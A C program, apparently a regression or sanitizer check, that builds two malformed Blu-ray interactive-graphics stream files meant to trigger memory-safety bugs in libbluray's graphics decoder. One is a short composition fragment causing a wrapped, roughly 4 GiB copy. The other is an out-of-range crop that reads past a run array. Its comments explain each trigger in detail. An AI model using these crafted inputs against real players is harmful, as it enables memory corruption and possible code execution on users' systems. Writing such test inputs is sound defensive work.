/*
 * Writes the two interactive-graphics transport streams the libbluray
 * rebuild check feeds to the graphics decoder.
 *
 * The streams follow what decoders/m2ts_demux.c accepts: 192-byte blocks,
 * each a 4-byte TP_extra_header followed by a 188-byte TS packet, and 32
 * blocks per aligned unit. The menu runtime's player thread hands exactly
 * one 6144-byte unit to the graphics controller per call, so each written
 * file is one or more whole units.
 *
 * Every segment rides in its own PES packet whose adaptation field trims
 * the TS payload to the segment. That keeps the demuxer from padding the
 * PES buffer with bytes behind the segment: the parsers read to the end of
 * the PES payload, and the composition and object segments would fail
 * their exact length checks on trailing padding.
 */

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define TS_BLOCK   192u
#define UNIT_SIZE  (32u * TS_BLOCK)

/* HDMV interactive-graphics PID. */
#define IG_PID     0x1400

typedef struct {
    uint8_t b[256];
    size_t  len;
} SEG;

static void put8(SEG *s, uint8_t v)
{
    s->b[s->len++] = v;
}

static void put16(SEG *s, uint16_t v)
{
    put8(s, (uint8_t)(v >> 8));
    put8(s, (uint8_t)v);
}

static void put24(SEG *s, uint32_t v)
{
    put8(s, (uint8_t)(v >> 16));
    put8(s, (uint8_t)(v >> 8));
    put8(s, (uint8_t)v);
}

/*
 * Segment header shared by all PGS/IG segment types: 8-bit type, 16-bit
 * length of the data that follows. The length is never re-checked before
 * the fragment join, but is kept exact so the streams stay well-formed.
 */
static void seg_header(SEG *s, uint8_t type, size_t data_len)
{
    put8(s, type);
    put16(s, (uint16_t)data_len);
}

/* The three bytes naming a composition inside an IG composition segment. */
static void composition_identity(SEG *s)
{
    put8(s, 0x00);
    put8(s, 0x01);
    put8(s, 0x00);
}

static void video_descriptor(SEG *s)
{
    put16(s, 1920);
    put16(s, 1080);
    put8(s, 0x10);
}

static void pes_block(uint8_t *blk, const SEG *s)
{
    size_t af = 188 - 5 - (9 + s->len);
    uint8_t *pes;

    memset(blk, 0, TS_BLOCK);
    blk[4] = 0x47;                          /* TS sync, after the 4-byte extra header */
    blk[5] = 0x40 | (uint8_t)(IG_PID >> 8); /* payload unit start indicator + PID high */
    blk[6] = (uint8_t)IG_PID;
    blk[7] = 0x30;                          /* adaptation field followed by payload */
    blk[8] = (uint8_t)af;                   /* adaptation field length: rest of the packet */

    pes = blk + 9 + af;
    pes[0] = 0x00;
    pes[1] = 0x00;
    pes[2] = 0x01;                          /* PES start code */
    pes[3] = 0x80;                          /* stream id, private stream 1 */
    /*
     * PES_packet_length is chosen so the demuxer's expected payload count
     * (pes_length + 6 - 9) equals the segment bytes in this packet: the PES
     * completes here instead of waiting for a second TS packet.
     */
    pes[4] = (uint8_t)((s->len + 3) >> 8);
    pes[5] = (uint8_t)(s->len + 3);
    pes[6] = 0x80;
    pes[7] = 0x00;                          /* no PTS, no DTS */
    pes[8] = 0x00;                          /* no PES header data */
    memcpy(pes + 9, s->b, s->len);
}

static void null_block(uint8_t *blk)
{
    memset(blk, 0, TS_BLOCK);
    blk[4] = 0x47;
    blk[5] = 0x1f;                          /* null packet PID 0x1fff */
    blk[6] = 0xff;
    blk[7] = 0x20;                          /* adaptation field, no payload: the demuxer skips it */
}

static void write_unit(const char *path, const SEG *const *segs, size_t count)
{
    uint8_t unit[UNIT_SIZE];
    FILE *f;
    size_t i;

    if (count > 32) {
        fprintf(stderr, "unit overflow: %zu segments\n", count);
        exit(1);
    }
    memset(unit, 0, sizeof(unit));
    for (i = 0; i < count; i++) {
        pes_block(unit + i * TS_BLOCK, segs[i]);
    }
    for (; i < 32; i++) {
        null_block(unit + i * TS_BLOCK);
    }

    f = fopen(path, "wb");
    if (!f) {
        perror(path);
        exit(1);
    }
    if (fwrite(unit, 1, sizeof(unit), f) != sizeof(unit)) {
        perror(path);
        exit(1);
    }
    fclose(f);
}

/*
 * A composition segment split into two fragments, the second one shorter
 * than the 12-byte header an interactive-graphics segment needs.
 *
 * The join in decoders/graphics_processor.c reads the second fragment's
 * sequence descriptor at offset 11, past its 11-byte payload but inside the
 * demuxer's 256-byte minimum buffer allocation, and then copies
 * (payload length - 12) bytes from it. The unsigned subtraction wraps, so
 * the copy length is about 4 GiB and the copy reads and writes far past
 * both fragments. The demuxer's minimum buffer size is what carries the
 * short fragment to the join at all; a fragment too short for even the
 * identity comparison is dropped before it.
 */
static void write_fragment_pair(const char *path)
{
    SEG frag1 = {{0}, 0}, frag2 = {{0}, 0};
    const SEG *segs[2];

    /* First fragment: header, identity, sequence descriptor saying more follows. */
    seg_header(&frag1, 0x18, 8);
    video_descriptor(&frag1);
    composition_identity(&frag1);
    put8(&frag1, 0x80);                     /* first in sequence, not last */
    put16(&frag1, 0x00);
    if (frag1.len != 14) {
        fprintf(stderr, "first fragment size %zu\n", frag1.len);
        exit(1);
    }

    /*
     * Second fragment: the same type and identity, but the payload stops
     * after the identity. It ends one byte short of the header the join
     * assumes.
     */
    seg_header(&frag2, 0x18, 8);
    video_descriptor(&frag2);
    composition_identity(&frag2);
    if (frag2.len != 11) {
        fprintf(stderr, "second fragment size %zu\n", frag2.len);
        exit(1);
    }

    segs[0] = &frag1;
    segs[1] = &frag2;
    write_unit(path, segs, 2);
}

/*
 * A complete display set whose page effect crops an 8-line object starting
 * 100 lines in.
 *
 * Rendering the effect calls rle_crop_object(), which skips crop_y lines by
 * walking run elements with no end check. The object decodes into a run
 * array with twice as many slots as it fills: the cropper reads the
 * filled half in the first eight lines, then the empty half. Under the
 * sanitizer, fresh small allocations are filled with 0xbe, so every empty
 * slot holds a run length of 0xbebe: each skipped line consumes exactly one
 * element, and the walk crosses the array boundary at a fixed line instead
 * of spinning on a zero-length element. The 100-line crop therefore reads
 * past the run array.
 */
static void write_crop_effect(const char *path)
{
    SEG ics = {{0}, 0}, pds = {{0}, 0}, ods = {{0}, 0}, end = {{0}, 0};
    const SEG *segs[4];
    size_t ic_data_len;

    /*
     * Interactive composition. The composition data length field is checked
     * against the bytes that follow it, so it is filled in after the exact
     * content size is known.
     */
    seg_header(&ics, 0x18, 59);
    video_descriptor(&ics);
    put16(&ics, 0x0000);                    /* composition number */
    put8(&ics, 0x00);                       /* composition state: epoch continues */
    put8(&ics, 0xC0);                       /* whole segment in one PES */
    put24(&ics, 0);                         /* composition data length, patched in below */
    ic_data_len = ics.len;

    put8(&ics, 0x80);                       /* stream model 1: no timeout fields; UI model always-on */
    put24(&ics, 0);                         /* user timeout */
    put8(&ics, 1);                          /* one page */

    put8(&ics, 0);                           /* page id 0 */
    put8(&ics, 0);                           /* page version 0 */
    memset(ics.b + ics.len, 0, 8); ics.len += 8;  /* page UO mask table */

    put8(&ics, 0);                           /* in-effect sequence: no windows */
    put8(&ics, 1);                           /* one effect */

    put24(&ics, 0);                          /* effect duration */
    put8(&ics, 0);                           /* palette id 0 */
    put8(&ics, 1);                           /* one composition object */

    put16(&ics, 0);                         /* object id 0: the one defined below */
    put8(&ics, 0);                          /* window id 0 */
    put8(&ics, 0x80);                        /* crop flag set */
    put16(&ics, 0);                         /* position x */
    put16(&ics, 0);                         /* position y */
    put16(&ics, 0);                         /* crop_x */
    put16(&ics, 100);                       /* crop_y: 100 lines into an 8-line object */
    put16(&ics, 8);                         /* crop_w */
    put16(&ics, 8);                         /* crop_h */

    put8(&ics, 0);                           /* out-effect sequence: no windows */
    put8(&ics, 0);                           /* out-effect sequence: no effects */
    put8(&ics, 0);                          /* animation frame rate */
    put16(&ics, 0);                         /* default selected button */
    put16(&ics, 0);                         /* default activated button */
    put8(&ics, 0);                          /* page palette id 0 */
    put8(&ics, 0);                          /* no button overlap groups */

    ics.b[ic_data_len - 3] = (uint8_t)((ics.len - ic_data_len) >> 16);
    ics.b[ic_data_len - 2] = (uint8_t)((ics.len - ic_data_len) >> 8);
    ics.b[ic_data_len - 1] = (uint8_t)(ics.len - ic_data_len);
    if (ics.len != 62) {
        fprintf(stderr, "composition segment size %zu\n", ics.len);
        exit(1);
    }

    /* Palette: one opaque entry, so the effect finds a palette. */
    seg_header(&pds, 0x14, 7);
    put8(&pds, 0);                           /* palette id 0 */
    put8(&pds, 0);                           /* palette version 0 */
    put8(&pds, 0);                           /* entry id 0 */
    put8(&pds, 235);                         /* Y */
    put8(&pds, 128);                         /* Cr */
    put8(&pds, 128);                         /* Cb */
    put8(&pds, 255);                         /* opacity */
    if (pds.len != 10) {
        fprintf(stderr, "palette segment size %zu\n", pds.len);
        exit(1);
    }

    /* Object 0: 8x8 pixels, eight runs of eight transparent pixels. */
    seg_header(&ods, 0x15, 27);
    put16(&ods, 0);                          /* object id 0 */
    put8(&ods, 0);                           /* object version 0 */
    put8(&ods, 0xC0);                        /* whole segment in one PES */
    put24(&ods, 20);                         /* object data: width + height + run data */
    put16(&ods, 8);                          /* width */
    put16(&ods, 8);                          /* height */
    for (int i = 0; i < 8; i++) {
        put8(&ods, 0x00);                   /* run: color 0, length follows */
        put8(&ods, 0x08);                   /* eight pixels */
    }
    if (ods.len != 30) {
        fprintf(stderr, "object segment size %zu\n", ods.len);
        exit(1);
    }

    seg_header(&end, 0x80, 0);
    if (end.len != 3) {
        fprintf(stderr, "end segment size %zu\n", end.len);
        exit(1);
    }

    segs[0] = &ics;
    segs[1] = &pds;
    segs[2] = &ods;
    segs[3] = &end;
    write_unit(path, segs, 4);
}

int main(int argc, char **argv)
{
    if (argc != 3) {
        fprintf(stderr, "usage: %s <fragment-pair-output> <crop-effect-output>\n", argv[0]);
        return 1;
    }
    write_fragment_pair(argv[1]);
    write_crop_effect(argv[2]);
    return 0;
}
